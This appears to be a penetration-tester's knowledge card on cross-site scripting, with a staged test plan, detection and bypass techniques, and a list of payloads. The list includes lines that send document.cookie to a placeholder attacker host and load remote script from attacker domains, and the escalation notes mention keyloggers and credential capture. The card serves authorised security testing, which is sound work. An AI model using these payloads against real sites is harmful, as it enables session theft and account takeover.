# XSS (Cross-Site Scripting)

`pentesting-web/xss-cross-site-scripting/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/README.md)

> Attacker-controlled input reflected/stored/used-by-JS executes arbitrary JavaScript in a victim's browser context, enabling session theft, credential capture, CSRF-token theft, SSRF pivots and even RCE in server-side renderers.

## Fire when you see (fingerprints)
- Any parameter/path/header/cookie value echoed verbatim into HTML, a tag attribute, or a <script> block (reflect a marker and check if < > " ' survive un-encoded)
- Input accessed by client JS sinks (location.href, innerHTML, document.write, eval) = DOM XSS
- callback/jsonp-style params whose value is executed as a function name e.g. ?callback=callbackFunc
- SSR state blobs in raw HTML: window.__PRELOADED_STATE__, <script type="application/json">, dangerouslySetInnerHTML with JSON.stringify
- AngularJS/Vue/Mavo markup (ng-app, {{ }}) → CSTI; React pages → React-specific sinks
- Response Content-Type text/xml, image/svg+xml, application/xhtml+xml; missing charset (enables ISO-2022-JP auto-detect)
- File-upload accepting SVG/image where svg <script> renders inline
- PDF/report generators echoing user input; email templates with |safe / autoescape disabled
- List-Unsubscribe header rendered as clickable <a> in webmail
- postMessage handlers that concatenate event.origin/event.data into a script src
- Emscripten/WASM modules (constant HTML template strings in writable linear memory)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* reflect a unique marker and find a controlled value reflected / stored / JS-accessed with `< > " '` surviving un-encoded — point at the exact param: `q`/`query` on a search endpoint, `html_content`/`content`/`comment` on comments, `nickname` or a social-URL field on a profile, a gift-message field, `locale`/`lang`, a `redirect*` param, or a Nuxt DOM sink reading `location.*` · *expect:* marker returns raw (not entity-encoded/stripped) in some context · *→* pass: P1 · fail: every context encodes/strips → stop.
- [P0.2] controlled attacker A (fires) + victim B (receives stored); proxy on + real browser; baseline the candidate request and record the EXACT reflection context (raw HTML / attribute / JS string / JS function-name).

**P1 · Surface mapping**
- [P1.1] Reflected — search `q`/`query` (results pages + a search API), catalog filters (`cat`,`sort`, category/type params), `locale`/`lang` and other feature-flag params, 404/error path reflection, `redirect`/`redirectTo`/`r_url` echoed into HTML.
- [P1.2] Stored — blog/article comments (`html_content`,`content`,`comment`, parent/reply chains), product reviews (`review`, positive/negative review fields), profile (`nickname`,`username`) and social-link fields (gaming/streaming profile URLs rendered as `href`, test `javascript:`), a gift-message field.
- [P1.3] Client/DOM & SSR — Nuxt/Vue DOM sinks (`v-html`/`innerHTML`, `location.href`/`hash`), `window.__NUXT__`/`__PRELOADED_STATE__` JSON in view-source, `callback` (JSONP function-name), `{{ }}` CSTI in Vue-interpolated regions.
- [P1.4] Universal/server-side & channels — SVG avatar upload (`avatar`/`avatar_url`/`file`) rendered inline, order-invoice/receipt PDF echoing billing fields (server-side XSS → file read/RCE), transactional-email templates + `List-Unsubscribe` header (webmail XSS), a third-party analytics/embed `postMessage`→script-loader, a partner-banner loader script (supply-chain).

**P2 · Detection probes**
- [P2.1] *do:* raw-HTML context — reflect a bare `<` in search/filter/locale · *expect:* `<` returned unchanged (not `&lt;`/stripped) · *→* pass: P3 · fail: try attribute/JS contexts.
- [P2.2] *do:* attribute context — test quote+tag breakout `">` and in-place handler (Payloads: `" autofocus onfocus=...`); on self-submitting SSO/login forms test `onformdata` (auto-fires without a click — card completeness note) · *expect:* handler/attribute lands outside the quoted value · *→* pass: P3 · fail: P2.3.
- [P2.3] *do:* JS-string / SSR-state / callback — string-break payloads `'-alert(1)-'` `';alert(1)//` and `</script>` breakout (Payloads); view-source the `__NUXT__` JSON for a literal `</script><svg…>`; set `callback=Vulnerable` and watch console for `Vulnerable is not defined` · *expect:* break-out executes or appears unescaped in source · *→* pass: P3 · fail: next surface / Bypasses table.

**P3 · Confirmation**
- [P3.1] *do:* deterministic — fire the context-correct executing payload (`<svg onload=alert(document.domain)>` or the attribute/JS variant in Payloads), one variable changed from baseline, in a real browser through proxy · *expect:* `alert(document.domain)` fires in the page origin (for stored: fires in victim B's session on load) · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* prove impact-grade read — swap `alert` for `document.cookie` exfil to Collaborator (Payloads) ONLY if the session cookie is not HttpOnly; else read a CSRF token from the DOM · *expect:* your own session cookie/token reaches your OAST sink · floor: your own account, benign token, no mass collection · *→* pass: P4.2.
- [P4.2] *do:* state-change — use the stolen token / live session to perform an account action on your OWN B account (start an email change) · *expect:* the action executes as B, driven by A's payload · *→* pass: P4.3.
- [P4.3] *do:* server-side rung — upload the SVG `<script>` (Payloads) as avatar, or inject into invoice fields, and open the server-rendered artifact · *expect:* script runs in the generator context (then probe file read with a benign path only) · floor: benign marker, no real file exfil (scope) · *→* pass: P5.

**P5 · Escalation & chaining**
- [P5.1] ride to ceiling: reflected → ATO by stealing the CSRF token then email/password change (→ `account-takeover.md`); stored comment/review/profile XSS firing in an admin/moderator session (share-to-admin / support mirroring) → privileged ATO. Pivots: self-XSS → stored via `cookie-tossing.md` from an in-scope subdomain; under strict CSP use `content-security-policy-csp-bypass` (whitelisted-CDN gadget, base tag).
- [P5.2] chain to siblings per pivot: → `dom-xss.md` (Nuxt sinks), → `client-side-template-injection-csti.md` (only if value lands inside a Vue-compiled region), → `postmessage` (a third-party embed/analytics loader with unchecked origin), → `server-side-xss-dynamic-pdf.md`/`pdf-injection.md` (invoice), → `xss-in-markdown.md` (comments), → `some-same-origin-method-execution.md` (callback restricted to `[\w._]`), → `reflected-file-download.md`.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture baseline (encoded/no-exec) + the executing request + the exact changed variable + before/after + raw req/resp + a browser screenshot/GIF of `alert(document.domain)` in origin (stored: in victim B's session) + HAR. Run the 8-gate. Severity = demonstrated ceiling: reflected exec = Medium/High by context; stored-in-admin or XSS→ATO = High/Critical; self-XSS with NO realistic delivery path = won't-fix, don't file. Redact cookies in all evidence.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control per surface (e.g. "search `q` HTML-encodes `<` → reflected refuted there; `html_content` comment stores raw → stored XSS confirmed in B's session") + evidence ref to this card's `## Live results` and engagement memory. Refutations are first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context headless browser loads the reflected/stored/DOM sink on a replay and a benign DOM marker EXECUTES in the page origin (sentinel `window.__x=1` / `console.log`) — NOT that the payload merely appears in the HTML source. For a STORED sink the marker must fire in the SECOND (victim B / admin-moderator) context on load, not in the author's. For a server-side renderer (dynamic-PDF / report / SVG-upload) the marker executes in the generator context, then a benign file-read probe scopes the higher sink.
- **Success shapes:** per context, each confirms differently (a miss in one is not a negative for the others) — raw-HTML-body (`<svg onload>` / `<img onerror>`); tag-attribute breakout (`" autofocus onfocus=…`), incl. the no-click auto-triggers `onformdata` on an auto-submitting `<form>` (fires on entry-list build, even via `HTMLFormElement.submit()`) and `popover`+`onbeforetoggle` for hidden/meta tags; JS-string / template-literal break (`'-…-'`, `;…//`, `${…}`) and `</script>` breakout (HTML parsed first → fires even inside a quoted string); SSR-state blob (`__NUXT__` / `__PRELOADED_STATE__` literal `</script>`); URL/`href` `javascript:`; JS-function-name/`callback` restricted to `[\w._]` → DOM-walk + SOME cross-DOM; server-side XSS (dynamic-PDF/report/SVG-upload) → marker in generator → file-read/RCE; WASM linear-memory template overwrite; `List-Unsubscribe` `javascript://` webmail; charset ISO-2022-JP differential (`%1B(J` / `%1B$@`, `document.characterSet=ISO-2022-JP`).
- **Benign proof (floor):** DOM marker only (`window.__x` / `console.log`), never `alert/confirm/prompt` (freezes automation); your own account; stored → fire in your OWN second (B) account, never a real user's context; server-side rung → benign marker + a benign non-secret file path, no real file exfil; stop at execution proof.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: reflected/self requiring interaction = Medium; STORED executing in another controlled user's (esp. admin/moderator) context = High; XSS→ATO (session/privileged action lands on own B) or server-side XSS→file-read/RCE = Critical. Self-XSS with no realistic delivery path = not filed.
- **Fallback:** clean deterministic oracle (headless DOM-marker execution, context-matched).

**Dedup:** per-input · key = each reflecting/storing/DOM sink (host + route-template + the param/field) × its reflection context — each injectable sink needs its own output-encoding fix; reflected XSS on two params of one endpoint = two findings (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Find a value you control reflected/stored/JS-accessed, then determine the exact context: raw HTML, inside a tag attribute, inside JS code/string/template-literal, or a JS function-name param
- Reflect a bare < and check if it is HTML-encoded, deleted, or returned unchanged — only unchanged is exploitable in raw HTML
- For attributes: test whether you can break out of the quote (") and the tag (>); if > is encoded, test event-handler injection in-place
- For JS context: test string-break payloads '-alert(1)-' , ';alert(1)// , \';alert(1)// and </script> breakout
- For callback params: set value to 'Vulnerable' and watch console for 'Vulnerable is not defined' type errors
- For SSR state: view-source (not DOM) for JSON in <script>; store </script><svg onload=...> and check if it appears literally vs <-escaped; <!--<script> breaking the page signals unescaped <
- Charset test: check Content-Type charset / <meta charset>; inject %1B(J or %1B$@ and read document.characterSet for ISO-2022-JP
- Audit post-sanitization transforms (e.g. BeautifulSoup get_text) that can reassemble <script> from split text nodes (second-order)


## Exploitation
- Raw HTML: inject new tag — <script>alert(1)</script>, <img src=x onerror=alert(1)>, <svg onload=alert(1)>; custom tag + onfocus + #id autofocus
- Attribute breakout: "><img ...> ; same-tag event injection " autofocus onfocus=alert(1) x= ; javascript:/data: in href/src; accesskey trick for unexploitable tags
- javascript: protocol usable in any href and most src (not <img>); data:text/html and base64/charset/svg variants
- JS string break-inject-repair: param=test";<INJECTION>;a=" ; template-literal ${alert(1)} ; </script> breakout works even inside quotes (HTML parsed first)
- Javascript-function/callback param restricted to [\w._]: walk DOM via firstElementChild/parentElement, call obj.method, escalate cross-DOM via SOME (Same-Origin Method Execution)
- DOM XSS via attacker-controlled sources into sinks; DOM clobbering
- eval(atob('...')) delivery; Unicode-escaped identifiers alert; dynamic <script> element for true global (eval const/let are block-scoped)
- JS without parentheses: alert`1`, onerror=eval;throw'=alert\x281\x29', DOMMatrix, tagged templates, Reflect.apply.call``, valueOf/toString hooks, Symbol.hasInstance
- Universal/server-side XSS: dynamic-PDF bots, Electron, SVG upload, generated reports with escaping disabled → can reach file read / RCE
- postMessage→script-loader: store event.origin then load ${host}/sdk/<pixelID>/iwl.js from a CSP-allowed origin
- WASM linear-memory overwrite of constant HTML template (e.g. '<article><p>%.*s</p></article>' → '<img src=1 onerror=%.*s>') → DOM XSS
- List-Unsubscribe javascript:// URI → stored webmail XSS; server-side unsubscribe fetch → SSRF (DKIM-gated in Nextcloud)


## Escalation
- Steal cookies (document.cookie exfil via img/fetch/sendBeacon) unless HttpOnly; then bypass HttpOnly where possible
- Capture credentials: fake login box, autofill password capture (onchange), const-shadowing of DoLogin handler, keylogger
- Steal CSRF token then perform state-changing action (email change) → account takeover
- Self-XSS → stored/admin: cookie-tossing from vulnerable subdomain, share profile with admin, session-mirroring support flows
- XSS→SSRF via ESI <esi:include> on cached sites; internal IP/port scanning via fetch/WebSocket timing
- Supply-chain stored XSS: backend concatenating user data into a shared SDK served to every consumer; missing SRI on takeover-able 3rd-party host
- Server-side XSS (PDF/report/XSLT) → arbitrary file read / RCE
- CSP-allowed-origin pivot to keep script execution under strict CSP (whitelisted CDN angular gadget, base tag, importmap remap to eval)


## Bypasses
- Random capitalization <ScRiPt>; double/nested tags <scr<script>ipt>; alt attribute separators / /*%00/ %0D %0C %0A %09 %2F
- Not-closed tags ending in " <" or " //"; backticks instead of parens onerror=alert`1`
- HTML-entity encoding in attribute values (decoded at runtime): ' ' ' etc.; URL-encode inside javascript: (decoded before exec); hex/octal escapes in iframe src
- Unicode-escaped identifiers alert; mixed HTML+Unicode; String.fromCharCode / atob to build strings without quotes
- on<event> separators between handler and = : %09 %20 %28 %2C %3B (browser-specific tables)
- WAF only inspects first inline JS statement → prefix (history.length); then real payload
- Charset/ISO-2022-JP encoding differential to negate server backslash-escaping or consume closing quotes
- Valid script Content-Types list (kSupportedJavascriptTypes) and script type=module/webbundle/importmap/speculationrules; XSS-capable web Content-Types (svg+xml, xhtml+xml, xml)
- String.replace special patterns $' $` $& to escape JSON-in-script
- Heavy obfuscation: JSFuck, jjencode, aaencode, katakana, []`+!${} charset only
- PHP FILTER_VALIDATE_EMAIL flag bypass "><svg/onload=...>"@x.y ; Ruby-on-Rails mass-assignment quote insertion
- 302-redirect header injection with mailto:// //x:1/ ws:// wss:// empty-Location to get body executed
- noscript trick; Chrome-cache; Shadow DOM; XSJail with/import()/arguments.callee.caller.arguments[1] require access


## Payloads
```
<img src=x onerror=alert(1)> / <svg onload=alert(1)> / <svg/onload=alert``>
" autofocus onfocus=alert(document.domain) x=
</script><img src=1 onerror=alert(document.domain)>
'-alert(document.domain)-'  ;alert(document.domain)//  \';alert(document.domain)//
?param=test";<INJECTION>;a="
`${alert(1)}`  and  javascript:alert(1) in href/src
</script><svg onload=alert(document.domain)>  (SSR __PRELOADED_STATE__)
eval(atob('BASE64'))
onerror=eval;throw'=alert\x281\x29'  /  alert`1`  /  Reflect.apply.call`${alert}${window}${[1337]}`
<img src=x onerror=this.src='http://ATTACKER/?c='+document.cookie>
'"><img src=x onerror="eval(atob(this.id))" id=BASE64>  (blind)
List-Unsubscribe: <javascript://attacker.tld/%0aconfirm(document.domain)>
<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg> (SVG upload)
{{constructor.constructor("import('//SERVER/script.js')")()}} (AngularJS)
```


## Tools
- PortSwigger XSS cheat-sheet (Copy tags/events to clipboard) + Burp Intruder for tag/event brute-force
- Burp Collaborator / OAST / xsshunter.com for blind XSS
- Tiny-XSS-Payloads (terjanq), PayloadsAllTheThings XSS, Auto_Wordlists xss.txt & xss_polyglots.txt, svg-cheatsheet
- Obfuscators: jsfuck.com, jjencode, aaencode, katakana.js, UglifyJS-online
- metasploit http_javascript_keylogger; GitHub JS keyloggers


## Notes
- Methodology: (1) find controlled value reflected/used, (2) identify exact context, (3) pick breakout per allowed symbols, (4) bypass filters, (5) if used-by-JS go DOM XSS.
- Browser parses HTML before JS, so </script> breakout works even inside quotes/strings.
- eval()-declared const/let are block-scoped and never become globals — inject a real <script> element for persistent global hooks.
- Missing-charset is treated as the root cause for ISO-2022-JP differential; fix = always declare charset=utf-8.
- Second-order XSS: re-check every transform applied AFTER sanitization and every alternate output consumer (stats path vs row renderer).
- Many sub-pages referenced: dom-xss, csti, dangling-markup, js-hoisting, SOME, abusing-service-workers, wasm-linear-memory, svg-sanitizer-bypasses, xss-in-markdown, server-side-xss-dynamic-pdf, pdf-injection — archived separately.
- File System Access API (showDirectoryPicker/createWritable) is a browser-native read/write primitive reachable once XSS/social-engineering approves a directory.


## Diagrams to review (not in text)
- `../../images/image (326).png` — DevTools Network/Elements panel showing page resource URLs rewritten to an external host via JSP getContextPath() manipulation (/attacker.example//.. producing //attacker.example/xss.js in a <script src>). Look at which resource rows point off-origin.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (326).png
- `../../images/EauBb2EX0AERaNK (1).jpg` — Tweet image depicting a WAF-bypass XSS payload using image/encoding tricks; open it to read the exact obfuscated payload string shown, which the prose does not transcribe.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/EauBb2EX0AERaNK (1).jpg


## Related
- client-side-template-injection-csti.md
- dom-xss.md
- dangling-markup-html-scriptless-injection
- reflected-file-download.md
- content-spoofing-text-injection.md
- some-same-origin-method-execution.md
- reverse-tab-nabbing.md
- clickjacking.md
- csrf-cross-site-request-forgery.md
- account-takeover.md
- server-side-xss-dynamic-pdf.md
- pdf-injection.md
- xss-in-markdown.md
- abusing-service-workers.md
- wasm-linear-memory-template-overwrite-xss.md
- svg-sanitizer-bypasses.md
- content-security-policy-csp-bypass
- react.md
- cookie-tossing.md
- xslt-server-side-injection



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Auto-submitting form / `onformdata` event (CVE-2026-58113, Siemens Teamcenter): when reflected input breaks out of a quoted attribute on a self-submitting <form>, inject onformdata — the `formdata` event fires during entry-list construction and runs WITHOUT a click, and even HTMLFormElement.submit() (which does NOT dispatch `submit`) still fires it. Decisive for reflected-attribute XSS on login/SSO redirect pages. Card has no mention of onformdata/formdata at all. Add as a distinct attribute-context auto-trigger primitive.
- JSP getContextPath link manipulation: apps that prepend request.getContextPath() to resource URLs in src/href/action can be forced to emit a protocol-relative //attacker.example/xss.js into a <script src> using HTML char refs (&sol;=/ , &num;=#) plus path-traversal segments (e.g. /&sol;attacker.example/xss.js&num;/..;/..;/app/test.jsp). The card only buries this in the 'Diagrams to review' note (image 326.png) — the actual technique/payload is absent from Detection/Exploitation text.
- popover + onbeforetoggle for 'unexploitable tags' (hidden inputs, meta tags) from PortSwigger: `<button popovertarget=x>` + `<input type=hidden ... popover id=x onbeforetoggle=alert(1)>`, and the meta-tag popover variant — a modern self-triggering primitive for hidden/meta contexts. Card only lists the older `accesskey` trick for unexploitable tags and omits the popover/onbeforetoggle technique.
